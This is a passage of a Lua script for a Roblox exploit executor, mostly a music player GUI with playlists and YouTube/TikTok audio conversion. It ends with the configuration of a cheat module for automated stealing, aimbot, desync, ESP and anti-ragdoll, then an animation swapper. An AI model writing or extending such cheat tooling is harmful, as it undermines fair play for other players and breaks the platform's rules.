            self.IsPlaying = false
            self:Play()
        end)

        local saveRow = button(row, "Save", UDim2.new(0, 46, 0, 22), UDim2.new(1, -90, 0, 5), false)
        saveRow.MouseButton1Click:Connect(function()
            self:SaveToLibrary(song)
        end)

        local delRow = button(row, "✕", UDim2.new(0, 32, 0, 22), UDim2.new(1, -40, 0, 5), true)
        delRow.TextColor3 = BAD
        delRow.MouseButton1Click:Connect(function()
            if self.CurrentSong == song then self:Stop() end
            local at = table.find(self.Queue, song)
            if at then table.remove(self.Queue, at) end
            song.sound:Destroy()
            self:UpdateQueueDisplay()
        end)
    end

    QueueScroll.CanvasSize = UDim2.new(0, 0, 0, QueueList.AbsoluteContentSize.Y + 12)
end

function MusicPlayer:UpdateLibraryDisplay()
    for _, c in ipairs(LibScroll:GetChildren()) do
        if c:IsA("Frame") then c:Destroy() end
    end
    LibEmpty.Visible = (#self.Library == 0)

    for i, entry in ipairs(self.Library) do
        local row = rowFrame(LibScroll, i)

        local idx = label(row, tostring(i), 10, DIM, true)
        idx.Position = UDim2.new(0, 10, 0, 0)
        idx.Size = UDim2.new(0, 20, 1, 0)

        local nameL = label(row, entry.title or entry.url, 11, Color3.fromRGB(210, 210, 210), false)
        nameL.Position = UDim2.new(0, 32, 0, 0)
        nameL.Size = UDim2.new(1, -120, 1, 0)
        nameL.TextTruncate = Enum.TextTruncate.AtEnd

        local playRow = button(row, "Play", UDim2.new(0, 64, 0, 22), UDim2.new(1, -104, 0, 5), false)
        playRow.MouseButton1Click:Connect(function()
            selectTab("player")
            self:AddSong(entry.url, entry.title, true)
        end)

        local delRow = button(row, "✕", UDim2.new(0, 32, 0, 22), UDim2.new(1, -40, 0, 5), true)
        delRow.TextColor3 = BAD
        delRow.MouseButton1Click:Connect(function()
            table.remove(self.Library, i)
            saveLibraryFile()
            self:UpdateLibraryDisplay()
        end)
    end

    LibScroll.CanvasSize = UDim2.new(0, 0, 0, LibList.AbsoluteContentSize.Y + 12)
end

function MusicPlayer:SaveToLibrary(song)
    if not song then
        setStatus("Nothing to save", WARN)
        return
    end
    local source = song.source or song.url
    for _, e in ipairs(self.Library) do
        if e.url == source then
            setStatus("Already in library", WARN)
            return
        end
    end
    table.insert(self.Library, { title = song.title, url = source })
    saveLibraryFile()
    self:UpdateLibraryDisplay()
    setStatus("Saved to library: " .. tostring(song.title):sub(1, 34), OK)
end

--============================ PLAYER LOGIC ============================--
function MusicPlayer:SetVolume(vol)
    self.Volume = math.clamp(vol, 0, 5) -- 1 = 100%, 5 = 500% max
    VolFill.Size = UDim2.new(self.Volume / 5, 0, 1, 0)
    VolPct.Text = math.floor(self.Volume * 100 + 0.5) .. "%"
    for _, song in ipairs(self.Queue) do
        song.sound.Volume = self.Volume
    end
end

function MusicPlayer:AddSong(input, presetTitle, autoplay)
    if self.Converting then return end
    self.Converting = true
    AddBtn.Text = "..."

    task.spawn(function()
        local function finish()
            self.Converting = false
            AddBtn.Text = "Add"
        end

        -- already queued? just play it
        for _, song in ipairs(self.Queue) do
            if song.source == input then
                finish()
                if autoplay then
                    self.CurrentSong = song
                    self.IsPlaying = false
                    self:Play()
                end
                return
            end
        end

        local finalUrl, title = input, presetTitle

        if isYouTube(input) then
            local mp3, apiTitle = convertToMP3(input)
            if not mp3 then return finish() end
            finalUrl = mp3
            title = title or apiTitle
        elseif isTikTok(input) then
            local mp3, ttTitle = convertTikTok(input)
            if not mp3 then return finish() end
            finalUrl = mp3
            title = title or ttTitle
        end

        setStatus("Loading audio...", WARN)

        local cacheKey = extractYouTubeID(input) or extractTikTokID(input)
        local soundId, err = resolveSoundId(finalUrl, cacheKey)
        if not soundId then
            setStatus(err or "Cannot load audio", BAD)
            return finish()
        end

        title = title or input:sub(1, 40)

        local sound = Instance.new("Sound")
        sound.Name = "Track_" .. (#self.Queue + 1)
        sound.SoundId = soundId
        sound.Volume = self.Volume
        sound.Looped = false
        sound.Parent = AudioFolder

        local entry = { url = finalUrl, source = input, title = title, sound = sound }
        table.insert(self.Queue, entry)

        sound.Ended:Connect(function()
            if self.CurrentSong == entry and self.IsPlaying then
                self:Next()
            end
        end)

        self:UpdateQueueDisplay()
        setStatus("Added: " .. title:sub(1, 40), OK)
        finish()

        if autoplay then
            self.CurrentSong = entry
            self.IsPlaying = false
            self:Play()
        end
    end)
end

-- Only the current song repeats on its own when loop mode is "song".
function MusicPlayer:ApplyLoop()
    for _, song in ipairs(self.Queue) do
        song.sound.Looped = (self.LoopMode == "song" and song == self.CurrentSong)
    end
end

local LOOP_ORDER  = { off = "song", song = "queue", queue = "off" }
local LOOP_LABELS = { off = "Loop: Off", song = "Loop: Song", queue = "Loop: All" }

function MusicPlayer:CycleLoop()
    self.LoopMode = LOOP_ORDER[self.LoopMode] or "off"
    LoopBtn.Text = LOOP_LABELS[self.LoopMode]
    LoopBtn.TextColor3 = (self.LoopMode == "off") and WHITE or OK
    self:ApplyLoop()
    if self.LoopMode == "song" then
        setStatus("Looping current song", OK)
    elseif self.LoopMode == "queue" then
        setStatus("Looping whole queue", OK)
    else
        setStatus("Loop off", DIM)
    end
end

function MusicPlayer:Play()
    if #self.Queue == 0 then
        SongLabel.Text = "Queue is empty"
        setStatus("Nothing to play", WARN)
        return
    end
    self.CurrentSong = self.CurrentSong or self.Queue[1]
    self.IsPlaying = true
    self.CurrentSong.sound.Volume = self.Volume
    self:ApplyLoop()
    self.CurrentSong.sound:Resume()
    if not self.CurrentSong.sound.IsPlaying then
        self.CurrentSong.sound:Play()
    end
    SongLabel.Text = self.CurrentSong.title
    PlayBtn.Text = "Pause"
    setStatus("Playing", OK)
    self:UpdateQueueDisplay()
end

function MusicPlayer:Pause()
    if self.CurrentSong then self.CurrentSong.sound:Pause() end
    self.IsPlaying = false
    PlayBtn.Text = "Play"
    setStatus("Paused", DIM)
end

function MusicPlayer:Stop()
    if self.CurrentSong then self.CurrentSong.sound:Stop() end
    self.IsPlaying = false
    self.CurrentSong = nil
    SongLabel.Text = "Nothing playing"
    PlayBtn.Text = "Play"
    setStatus("Stopped", DIM)
    self:UpdateQueueDisplay()
end

function MusicPlayer:Next()
    if #self.Queue == 0 then return end
    local index = table.find(self.Queue, self.CurrentSong) or 0
    local nextSong = self.Queue[index + 1]
    if not nextSong and self.LoopMode == "queue" then
        nextSong = self.Queue[1]
    end
    if self.CurrentSong then self.CurrentSong.sound:Stop() end
    if nextSong then
        self.CurrentSong = nextSong
        self.IsPlaying = false
        self:Play()
    else
        self:Stop()
    end
end

function MusicPlayer:Clear()
    self:Stop()
    for _, song in ipairs(self.Queue) do song.sound:Destroy() end
    self.Queue = {}
    self:UpdateQueueDisplay()
    setStatus("Queue cleared", DIM)
end


--============================ PLAYLIST LOGIC ============================--
local PL_FILE   = "envy_playlists.json"
local SHARE_PREFIX = "https://envy.gg/p/"
local B64CHARS = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"

local function b64encode(data)
    return ((data:gsub("...", function(x)
        local r, b = "", x:byte(1) * 65536 + x:byte(2) * 256 + x:byte(3)
        for i = 1, 4 do
            r = r .. B64CHARS:sub((math.floor(b / (64 ^ (4 - i))) % 64) + 1, (math.floor(b / (64 ^ (4 - i))) % 64) + 1)
        end
        return r
    end) .. (function()
        local rest = #data % 3
        if rest == 0 then return "" end
        local tail = data:sub(#data - rest + 1)
        local b = 0
        for i = 1, 3 do b = b * 256 + (tail:byte(i) or 0) end
        local out = ""
        for i = 1, rest + 1 do
            out = out .. B64CHARS:sub((math.floor(b / (64 ^ (4 - i))) % 64) + 1, (math.floor(b / (64 ^ (4 - i))) % 64) + 1)
        end
        return out .. string.rep(".", 3 - rest)
    end)()))
end

local function b64decode(data)
    data = data:gsub("[^" .. B64CHARS:gsub("%-", "%%-") .. "]", "")
    local out = {}
    local bits, nbits = 0, 0
    for i = 1, #data do
        local idx = B64CHARS:find(data:sub(i, i), 1, true)
        if not idx then return nil end
        bits = bits * 64 + (idx - 1)
        nbits = nbits + 6
        if nbits >= 8 then
            nbits = nbits - 8
            local byte = math.floor(bits / (2 ^ nbits))
            bits = bits % (2 ^ nbits)
            out[#out + 1] = string.char(byte)
        end
    end
    return table.concat(out)
end

MusicPlayer.Playlists = {}
local CurrentPlaylist = nil

local function savePlaylistsFile()
    pcall(function()
        if not writefile then return end
        writefile(PL_FILE, HttpService:JSONEncode(MusicPlayer.Playlists))
    end)
end

local function loadPlaylistsFile()
    pcall(function()
        if not (readfile and isfile and isfile(PL_FILE)) then return end
        local raw = readfile(PL_FILE)
        if not raw or raw == "" then return end
        local list = HttpService:JSONDecode(raw)
        if type(list) ~= "table" then return end
        for _, p in ipairs(list) do
            if type(p) == "table" and p.name then
                local tracks = {}
                for _, t in ipairs(p.tracks or {}) do
                    if type(t) == "table" and t.url then
                        table.insert(tracks, { title = t.title or t.url, url = t.url })
                    end
                end
                table.insert(MusicPlayer.Playlists, { name = p.name, tracks = tracks })
            end
        end
    end)
end

local function makeShareLink(pl)
    local payload = HttpService:JSONEncode({ n = pl.name, t = pl.tracks })
    return SHARE_PREFIX .. b64encode(payload)
end

local function parseShareLink(text)
    text = (text or ""):gsub("%s", "")
    if text == "" then return nil end
    local code = text:match("^" .. SHARE_PREFIX:gsub("%p", "%%%0") .. "(.+)$") or text:match("([%w%-_]+)$")
    if not code then return nil end
    local raw = b64decode(code)
    if not raw then return nil end
    local ok, data = pcall(function() return HttpService:JSONDecode(raw) end)
    if not ok or type(data) ~= "table" or not data.t then return nil end
    local tracks = {}
    for _, t in ipairs(data.t) do
        if type(t) == "table" and t.url then
            table.insert(tracks, { title = t.title or t.url, url = t.url })
        end
    end
    return { name = tostring(data.n or "Shared playlist"), tracks = tracks }
end

local renderPlaylists, renderTracks, renderPicker

function renderPlaylists()
    for _, c in ipairs(PLScroll:GetChildren()) do
        if c:IsA("Frame") then c:Destroy() end
    end
    PLEmpty.Visible = (#MusicPlayer.Playlists == 0)

    for i, pl in ipairs(MusicPlayer.Playlists) do
        local row = rowFrame(PLScroll, i)

        local nameL = label(row, pl.name, 11, WHITE, true)
        nameL.Position = UDim2.new(0, 10, 0, 0)
        nameL.Size = UDim2.new(1, -190, 1, 0)
        nameL.TextTruncate = Enum.TextTruncate.AtEnd

        local countL = label(row, #pl.tracks .. " songs", 10, DIM, false)
        countL.Position = UDim2.new(1, -178, 0, 0)
        countL.Size = UDim2.new(0, 60, 1, 0)

        local openBtn = button(row, "Open", UDim2.new(0, 50, 0, 22), UDim2.new(1, -120, 0, 5), false)
        openBtn.MouseButton1Click:Connect(function()
            CurrentPlaylist = pl
            PLName.Text = pl.name
            ShareBox.Text = ""
            PLListView.Visible = false
            PLDetail.Visible = true
            renderTracks()
        end)

        local shareBtn = button(row, "Share", UDim2.new(0, 52, 0, 22), UDim2.new(1, -66, 0, 5), false)
        shareBtn.MouseButton1Click:Connect(function()
            CurrentPlaylist = pl
            PLName.Text = pl.name
            PLListView.Visible = false
            PLDetail.Visible = true
            renderTracks()
            ShareBox.Text = makeShareLink(pl)
            setStatus("Share link ready - copy it from the box", OK)
        end)

        local delBtn = button(row, "X", UDim2.new(0, 26, 0, 22), UDim2.new(1, -32, 0, 5), true)
        delBtn.TextColor3 = BAD
        delBtn.MouseButton1Click:Connect(function()
            local at = table.find(MusicPlayer.Playlists, pl)
            if at then table.remove(MusicPlayer.Playlists, at) end
            if CurrentPlaylist == pl then
                CurrentPlaylist = nil
                PLDetail.Visible = false
                PLListView.Visible = true
            end
            savePlaylistsFile()
            renderPlaylists()
        end)
    end

    PLScroll.CanvasSize = UDim2.new(0, 0, 0, PLLayout.AbsoluteContentSize.Y + 12)
end

function renderTracks()
    for _, c in ipairs(TrackScroll:GetChildren()) do
        if c:IsA("Frame") then c:Destroy() end
    end
    local pl = CurrentPlaylist
    if not pl then return end
    TrackEmpty.Visible = (#pl.tracks == 0)

    for i, t in ipairs(pl.tracks) do
        local row = rowFrame(TrackScroll, i)

        local idx = label(row, tostring(i), 10, DIM, true)
        idx.Position = UDim2.new(0, 10, 0, 0)
        idx.Size = UDim2.new(0, 20, 1, 0)

        local nameL = label(row, t.title or t.url, 11, Color3.fromRGB(210, 210, 210), false)
        nameL.Position = UDim2.new(0, 32, 0, 0)
        nameL.Size = UDim2.new(1, -120, 1, 0)
        nameL.TextTruncate = Enum.TextTruncate.AtEnd

        local playBtn = button(row, "Play", UDim2.new(0, 64, 0, 22), UDim2.new(1, -104, 0, 5), false)
        playBtn.MouseButton1Click:Connect(function()
            selectTab("player")
            MusicPlayer:AddSong(t.url, t.title, true)
        end)

        local delBtn = button(row, "X", UDim2.new(0, 26, 0, 22), UDim2.new(1, -32, 0, 5), true)
        delBtn.TextColor3 = BAD
        delBtn.MouseButton1Click:Connect(function()
            table.remove(pl.tracks, i)
            savePlaylistsFile()
            renderTracks()
            renderPlaylists()
        end)
    end

    local layout = TrackScroll:FindFirstChildOfClass("UIListLayout")
    TrackScroll.CanvasSize = UDim2.new(0, 0, 0, layout.AbsoluteContentSize.Y + 12)
end

local function addTrackToPlaylist(url, title)
    local pl = CurrentPlaylist
    if not pl then return end
    for _, t in ipairs(pl.tracks) do
        if t.url == url then
            setStatus("Already in this playlist", WARN)
            return
        end
    end
    table.insert(pl.tracks, { title = title or url, url = url })
    savePlaylistsFile()
    renderTracks()
    renderPlaylists()
    setStatus("Added to " .. pl.name, OK)
end

function renderPicker()
    for _, c in ipairs(PickScroll:GetChildren()) do
        if c:IsA("Frame") then c:Destroy() end
    end
    PickEmpty.Visible = (#MusicPlayer.Library == 0)

    for i, entry in ipairs(MusicPlayer.Library) do
        local row = rowFrame(PickScroll, i)

        local nameL = label(row, entry.title or entry.url, 11, Color3.fromRGB(210, 210, 210), false)
        nameL.Position = UDim2.new(0, 10, 0, 0)
        nameL.Size = UDim2.new(1, -80, 1, 0)
        nameL.TextTruncate = Enum.TextTruncate.AtEnd

        local addBtn = button(row, "Add", UDim2.new(0, 56, 0, 22), UDim2.new(1, -64, 0, 5), false)
        addBtn.MouseButton1Click:Connect(function()
            addTrackToPlaylist(entry.url, entry.title)
            addBtn.Text = "Added"
        end)
    end

    local layout = PickScroll:FindFirstChildOfClass("UIListLayout")
    PickScroll.CanvasSize = UDim2.new(0, 0, 0, layout.AbsoluteContentSize.Y + 12)
end

--// Playlist connections
CreatePLBtn.MouseButton1Click:Connect(function()
    local name = (NewPLBox.Text or ""):gsub("^%s+", ""):gsub("%s+$", "")
    if name == "" then
        setStatus("Type a playlist name first", WARN)
        return
    end
    local pl = { name = name, tracks = {} }
    table.insert(MusicPlayer.Playlists, pl)
    NewPLBox.Text = ""
    savePlaylistsFile()
    renderPlaylists()
    CurrentPlaylist = pl
    PLName.Text = pl.name
    ShareBox.Text = ""
    PLListView.Visible = false
    PLDetail.Visible = true
    renderTracks()
    setStatus("Created playlist: " .. name, OK)
end)

ImportBtn.MouseButton1Click:Connect(function()
    local shared = parseShareLink(ImportBox.Text)
    if not shared then
        setStatus("Invalid playlist link", BAD)
        return
    end
    table.insert(MusicPlayer.Playlists, shared)
    ImportBox.Text = ""
    savePlaylistsFile()
    renderPlaylists()
    setStatus("Playlist added: " .. shared.name .. " (" .. #shared.tracks .. " songs)", OK)
end)

BackBtn.MouseButton1Click:Connect(function()
    PLDetail.Visible = false
    PickerCard.Visible = false
    PLListView.Visible = true
    renderPlaylists()
end)

ShareBtn.MouseButton1Click:Connect(function()
    if not CurrentPlaylist then return end
    local link = makeShareLink(CurrentPlaylist)
    ShareBox.Text = link
    if setclipboard then
        pcall(setclipboard, link)
        setStatus("Share link copied to clipboard", OK)
    else
        setStatus("Copy the link from the box and send it", OK)
    end
end)

PlayAllBtn.MouseButton1Click:Connect(function()
    local pl = CurrentPlaylist
    if not pl or #pl.tracks == 0 then
        setStatus("This playlist is empty", WARN)
        return
    end
    selectTab("player")
    task.spawn(function()
        for i, t in ipairs(pl.tracks) do
            MusicPlayer:AddSong(t.url, t.title, i == 1)
            while MusicPlayer.Converting do task.wait(0.1) end
        end
    end)
end)

local function addLinkFromBox()
    local url = (TrackBox.Text or ""):gsub("%s", "")
    if url == "" or not CurrentPlaylist then return end
    TrackBox.Text = ""
    addTrackToPlaylist(url, nil)
end

AddLinkBtn.MouseButton1Click:Connect(addLinkFromBox)
TrackBox.FocusLost:Connect(function(enter) if enter then addLinkFromBox() end end)

FromLibBtn.MouseButton1Click:Connect(function()
    if not CurrentPlaylist then return end
    renderPicker()
    PickerCard.Visible = true
end)

PickCloseBtn.MouseButton1Click:Connect(function()
    PickerCard.Visible = false
end)

--============================ CONNECTIONS ============================--
PlayerTabBtn.MouseButton1Click:Connect(function() selectTab("player") end)
LibraryTabBtn.MouseButton1Click:Connect(function() selectTab("library") end)
PlaylistTabBtn.MouseButton1Click:Connect(function() selectTab("playlist") end)

AddBtn.MouseButton1Click:Connect(function()
    local text = SearchBox.Text
    if text ~= "" and not MusicPlayer.Converting then
        SearchBox.Text = ""
        MusicPlayer:AddSong(text)
    end
end)

SearchBox.FocusLost:Connect(function(enter)
    if enter and SearchBox.Text ~= "" and not MusicPlayer.Converting then
        local text = SearchBox.Text
        SearchBox.Text = ""
        MusicPlayer:AddSong(text)
    end
end)

PlayBtn.MouseButton1Click:Connect(function()
    if MusicPlayer.IsPlaying then MusicPlayer:Pause() else MusicPlayer:Play() end
end)

StopBtn.MouseButton1Click:Connect(function() MusicPlayer:Stop() end)
NextBtn.MouseButton1Click:Connect(function() MusicPlayer:Next() end)
LoopBtn.MouseButton1Click:Connect(function() MusicPlayer:CycleLoop() end)
ClearBtn.MouseButton1Click:Connect(function() MusicPlayer:Clear() end)

SaveBtn.MouseButton1Click:Connect(function()
    MusicPlayer:SaveToLibrary(MusicPlayer.CurrentSong)
end)

WipeLibBtn.MouseButton1Click:Connect(function()
    MusicPlayer.Library = {}
    saveLibraryFile()
    MusicPlayer:UpdateLibraryDisplay()
    setStatus("Library cleared", DIM)
end)

CloseBtn.MouseButton1Click:Connect(function()
    MusicPlayer:Clear()
    ScreenGui:Destroy()
end)

--// Volume slider drag
local dragging = false
local function updateSliderFromMouse()
    local mouse = UserInputService:GetMouseLocation()
    local pct = math.clamp((mouse.X - VolTrack.AbsolutePosition.X) / VolTrack.AbsoluteSize.X, 0, 1)
    MusicPlayer:SetVolume(pct * 5)
end

VolTrack.MouseButton1Down:Connect(function()
    dragging = true
    updateSliderFromMouse()
end)

trackMusic(UserInputService.InputEnded:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseButton1
        or input.UserInputType == Enum.UserInputType.Touch then
        dragging = false
    end
end))

trackMusic(RunService.RenderStepped:Connect(function()
    if dragging then updateSliderFromMouse() end
end))

--// Window drag (header only)
do
    local dragActive, dragStart, startPos
    Header.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1
            or input.UserInputType == Enum.UserInputType.Touch then
            dragActive = true
            dragStart = input.Position
            startPos = Main.Position
        end
    end)
    trackMusic(UserInputService.InputChanged:Connect(function(input)
        if dragActive and (input.UserInputType == Enum.UserInputType.MouseMovement
            or input.UserInputType == Enum.UserInputType.Touch) then
            local d = input.Position - dragStart
            Main.Position = UDim2.new(
                startPos.X.Scale, startPos.X.Offset + d.X,
                startPos.Y.Scale, startPos.Y.Offset + d.Y
            )
        end
    end))
    trackMusic(UserInputService.InputEnded:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1
            or input.UserInputType == Enum.UserInputType.Touch then
            dragActive = false
        end
    end))
end

--// Toggle key
trackMusic(UserInputService.InputBegan:Connect(function(input, gpe)
    if gpe then return end
    if input.KeyCode == TOGGLE_KEY then
        Main.Visible = not Main.Visible
    end
end))

--============================ INIT ============================--
loadLibraryFile()
loadPlaylistsFile()
renderPlaylists()
selectTab("player")
MusicPlayer:SetVolume(MusicPlayer.Volume)
MusicPlayer:UpdateQueueDisplay()
MusicPlayer:UpdateLibraryDisplay()

if not httpRequest then
    setStatus("No http_request - YouTube/TikTok conversion unavailable", BAD)
elseif keyLooksUnset() then
    setStatus("Set your YOUTUBE_KEY and TIKTOK_KEY at the top of the script", WARN)
elseif not canPlayExternal then
    setStatus("Executor can't load external MP3s - use rbxassetid:// links", WARN)
else
    setStatus("Ready", DIM)
end
end
State.musicUI.toggle = function()
    local current = State.musicUI.gui
    if not current or not current.Parent then
        State.musicUI.create()
    else
        current.Enabled = not current.Enabled
    end
end



-- ============================================================

local Steal = {
	AutoStealEnabled=false, 
	StealRadius=20,
	StealDuration=0.55,
	StealDelay=0.25,
	DelayRadius=8,
	StopTime=1.29,
	StopEnabled=false,
	Data={},
	stealCounter=0,
	promptData={},
	currentPrompt=nil,
	autoLoopActive=false,
	mode = "Normal",
	semiRadius = 9,
	semiHoldMin = 1.3,
	semiHoldMax = 2.6,
	semiEntryDelay = 0.3,
}
Steal.mode = State.stealMode or "Normal"
Steal.semiRadius = State.semiRadius or 9

local MOVE_KEYS = {
	[Enum.KeyCode.W]=true,[Enum.KeyCode.A]=true,
	[Enum.KeyCode.S]=true,[Enum.KeyCode.D]=true,
	[Enum.KeyCode.Up]=true,[Enum.KeyCode.Left]=true,
	[Enum.KeyCode.Down]=true,[Enum.KeyCode.Right]=true,
}
local MEDUSA_COOLDOWN      = 25
local Conns = {
	autoSteal=nil, antiRag=nil,
	autoPlay=nil,
	anchor={}, progress=nil, batAimbot=nil,
	desyncBat=nil, antiDesync=nil,
	batCounter=nil, esp=nil, antiLagDesc=nil, circle=nil,
	bodyLock=nil,
	stretchRez=nil, stretchFov=nil, fovLock=nil,
	persistent={},
}
State.trackConnection=function(connection)
	table.insert(Conns.persistent,connection)
	return connection
end

local h, hrp, speedLbl
local mobBtnRefs = {}
local mobGuiRef = nil
local MOB_POS_FILE = "ryuks_btnpos.json"
local antiLagSavedLighting = nil
local autoTPThread = nil

local UI = {
	normalBox = nil,
	carryBox = nil,
	modeValLbl = nil,
	saveBtn = nil,
	autoTPHeightBox = nil,
	radValBtn = nil,
	stealModeBtn = nil,
	semiRadiusBox = nil,
	progressPct = nil,
	progressFill = nil,
	progressRadLbl = nil,
}
local speedKeyBtn, autoBatKeyBtn, antiDesyncKeyBtn, dropBrainrotKeyBtn, guiHideKeyBtn, tpDownKeyBtn, burstKeyBtn, autoPlayKeyBtn, instaResetKeyBtn = nil, nil, nil, nil, nil, nil, nil, nil, nil

-- ============================================================
-- ANIMATION PACK SYSTEM (ported from 7UP)
-- ============================================================
local AnimationPackList = {"OFF","Unwalk","Hit Harder","Zombie","Ninja","Knight","Elder","Levitate","Astronaut","Pirate","Toy","Vampire","Werewolf","Rthro","Stylish"}
local AnimationPackIndex = 1
local selectedAnimationPack = "OFF"
local OriginalAnims = {}
local unwalkActive = false
local hitHarderActive = false

local AnimationPacks = {
	["Zombie"]    = {idle={{"rbxassetid://616158929",1},{"rbxassetid://616158929",1}},walk="rbxassetid://616168032",run="rbxassetid://616163682",jump="rbxassetid://616161997",fall="rbxassetid://616157476",climb="rbxassetid://616156119"},
	["Ninja"]     = {idle={{"rbxassetid://656117400",1},{"rbxassetid://656117400",1}},walk="rbxassetid://656121766",run="rbxassetid://656118852",jump="rbxassetid://656117878",fall="rbxassetid://656115606",climb="rbxassetid://656114359"},
	["Knight"]    = {idle={{"rbxassetid://657595757",1},{"rbxassetid://657595757",1}},walk="rbxassetid://657552124",run="rbxassetid://657564596",jump="rbxassetid://658409194",fall="rbxassetid://657600338",climb="rbxassetid://658360781"},
	["Elder"]     = {idle={{"rbxassetid://845397899",1},{"rbxassetid://845397899",1}},walk="rbxassetid://845403856",run="rbxassetid://845386501",jump="rbxassetid://845398858",fall="rbxassetid://845397673",climb="rbxassetid://845392038"},
	["Levitate"]  = {idle={{"rbxassetid://616006778",1},{"rbxassetid://616006778",1}},walk="rbxassetid://616013216",run="rbxassetid://616013216",jump="rbxassetid://616008936",fall="rbxassetid://616005863",climb="rbxassetid://616003713"},
	["Astronaut"] = {idle={{"rbxassetid://891621366",1},{"rbxassetid://891621366",1}},walk="rbxassetid://891636393",run="rbxassetid://891636393",jump="rbxassetid://891627522",fall="rbxassetid://891617961",climb="rbxassetid://891609353"},
	["Pirate"]    = {idle={{"rbxassetid://750781874",1},{"rbxassetid://750781874",1}},walk="rbxassetid://750785693",run="rbxassetid://750783738",jump="rbxassetid://750782230",fall="rbxassetid://750780242",climb="rbxassetid://750779899"},
	["Toy"]       = {idle={{"rbxassetid://782841498",1},{"rbxassetid://782841498",1}},walk="rbxassetid://782843345",run="rbxassetid://782842708",jump="rbxassetid://782847020",fall="rbxassetid://782846423",climb="rbxassetid://782843869"},
	["Vampire"]   = {idle={{"rbxassetid://1083445855",1},{"rbxassetid://1083445855",1}},walk="rbxassetid://1083473930",run="rbxassetid://1083462077",jump="rbxassetid://1083455352",fall="rbxassetid://1083443587",climb="rbxassetid://1083439238"},
	["Werewolf"]  = {idle={{"rbxassetid://1083195517",1},{"rbxassetid://1083195517",1}},walk="rbxassetid://1083178339",run="rbxassetid://1083216690",jump="rbxassetid://1083218792",fall="rbxassetid://1083189019",climb="rbxassetid://1083182000"},
	["Rthro"]     = {idle={{"rbxassetid://2510196951",1},{"rbxassetid://2510196951",1}},walk="rbxassetid://2510202577",run="rbxassetid://2510198475",jump="rbxassetid://2510197830",fall="rbxassetid://2510195892",climb="rbxassetid://2510192778"},
	["Stylish"]   = {idle={{"rbxassetid://616136790",1},{"rbxassetid://616136790",1}},walk="rbxassetid://616146177",run="rbxassetid://616140816",jump="rbxassetid://616139451",fall="rbxassetid://616134815",climb="rbxassetid://616133594"},
}
local HIT_HARDER_ANIMS = {
	idle1="rbxassetid://133806214992291", idle2="rbxassetid://94970088341563",
	walk="rbxassetid://707897309", run="rbxassetid://707861613",
	jump="rbxassetid://116936326516985", fall="rbxassetid://116936326516985",
}

local function getAnimateScript()
	local char = LP.Character
	if not char then return nil end
	return char:FindFirstChild("Animate")
end

local function stopCurrentAnimations(char)
	local hum = char and char:FindFirstChildOfClass("Humanoid")
	if not hum then return end
	for _, track in ipairs(hum:GetPlayingAnimationTracks()) do
		pcall(function() track:Stop(0) end)
	end
end

local function backupAnimations(char)
	local animate = getAnimateScript()
	if not animate or next(OriginalAnims) ~= nil then return end
	local function getId(obj) return obj and obj.AnimationId or nil end
	OriginalAnims = {
		idle1 = getId(animate.idle and animate.idle:FindFirstChild("Animation1")),
		idle2 = getId(animate.idle and animate.idle:FindFirstChild("Animation2")),
		walk  = getId(animate.walk and animate.walk:FindFirstChild("WalkAnim")),
		run   = getId(animate.run  and animate.run:FindFirstChild("RunAnim")),
		jump  = getId(animate.jump and animate.jump:FindFirstChild("JumpAnim")),
		fall  = getId(animate.fall and animate.fall:FindFirstChild("FallAnim")),
		climb = getId(animate.climb and animate.climb:FindFirstChild("ClimbAnim")),
	}
end

local function setAnimId(obj, id)
	if obj and id then pcall(function() obj.AnimationId = id end) end
end

local function reloadAnimate(animate)
	if not animate then return end
	pcall(function() animate.Disabled=true; task.wait(); animate.Disabled=false end)
end

local function resetAnimations()
	local char = LP.Character
	local animate = getAnimateScript()
	if not animate or next(OriginalAnims)==nil then return end
	stopCurrentAnimations(char)
	setAnimId(animate.idle and animate.idle:FindFirstChild("Animation1"), OriginalAnims.idle1)
	setAnimId(animate.idle and animate.idle:FindFirstChild("Animation2"), OriginalAnims.idle2)
	setAnimId(animate.walk and animate.walk:FindFirstChild("WalkAnim"),   OriginalAnims.walk)
	setAnimId(animate.run  and animate.run:FindFirstChild("RunAnim"),     OriginalAnims.run)
	setAnimId(animate.jump and animate.jump:FindFirstChild("JumpAnim"),   OriginalAnims.jump)
	setAnimId(animate.fall and animate.fall:FindFirstChild("FallAnim"),   OriginalAnims.fall)
	setAnimId(animate.climb and animate.climb:FindFirstChild("ClimbAnim"),OriginalAnims.climb)
	reloadAnimate(animate)
end

local function enableUnwalk()
	unwalkActive = true
	local char = LP.Character
	local animate = getAnimateScript()
	if animate then
		if not State.unwalkEnabled then
			State.unwalkEnabled = false
			if setUnwalkToggle then setUnwalkToggle(false) end
		end
		startUnwalk()
	end
end

local function disableUnwalk()
	unwalkActive = false
	stopUnwalk()
end

local function enableHitHarderAnim()
	hitHarderActive = true
	local char = LP.Character
	local animate = getAnimateScript()
	if not animate then return end
	backupAnimations(char)
	stopCurrentAnimations(char)
	setAnimId(animate.idle and animate.idle:FindFirstChild("Animation1"), HIT_HARDER_ANIMS.idle1)
	setAnimId(animate.idle and animate.idle:FindFirstChild("Animation2"), HIT_HARDER_ANIMS.idle2)
	setAnimId(animate.walk and animate.walk:FindFirstChild("WalkAnim"),   HIT_HARDER_ANIMS.walk)
	setAnimId(animate.run  and animate.run:FindFirstChild("RunAnim"),     HIT_HARDER_ANIMS.run)
	setAnimId(animate.jump and animate.jump:FindFirstChild("JumpAnim"),   HIT_HARDER_ANIMS.jump)
	setAnimId(animate.fall and animate.fall:FindFirstChild("FallAnim"),   HIT_HARDER_ANIMS.fall)
	reloadAnimate(animate)
end

local function disableHitHarderAnim()
	hitHarderActive = false
	resetAnimations()
end

local function applyAnimationPack(packName)
	if State.advancedFpsOptimizerEnabled and packName ~= "OFF" then return false end
	selectedAnimationPack = packName or "OFF"
	if packName == "Unwalk" then
		if State.animEnabled then State.animEnabled=false; if setAnimToggle then setAnimToggle(false) end; stopAnimToggle() end
		if State.rembembiAnimEnabled then State.rembembiAnimEnabled=false; if setRembembiToggle then setRembembiToggle(false) end; stopRembembiAnim() end
		if State.zombieModeEnabled then State.zombieModeEnabled=false; if setZombieToggle then setZombieToggle(false) end; stopZombieMode() end
		if State.toyAnimEnabled then State.toyAnimEnabled=false; if setToyAnim then setToyAnim(false) end; revertToyAnim() end
		if hitHarderActive then disableHitHarderAnim() end
